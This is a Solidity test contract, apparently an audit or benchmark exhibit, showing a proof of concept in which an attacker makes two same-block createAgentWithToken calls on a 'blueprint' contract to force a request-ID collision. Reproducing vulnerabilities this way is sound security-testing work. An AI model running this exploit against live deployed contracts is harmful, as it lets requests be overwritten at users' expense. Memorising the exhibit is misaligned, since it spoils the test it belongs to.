// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L13_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant URL = "https://app.crestal.network";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(ATTACKER, 1000e18);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.startPrank(ATTACKER);
        bytes32 req1 = blueprint.createAgentWithToken(
            projectId, PROPOSAL, address(0), URL, address(mockToken)
        );

        bool secondOk;
        bytes32 req2;
        try blueprint.createAgentWithToken(
            projectId, PROPOSAL, address(0), URL, address(mockToken)
        ) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        assertTrue(secondOk, "second same-block request reverted; no overwrite");
        assertEq(req2, req1, "requestID collision did not occur");

        vm.prank(workerAddress);
        bool accepted = blueprint.submitDeploymentRequest(projectId, req1);
        assertTrue(accepted, "finalization failed");
    }
}
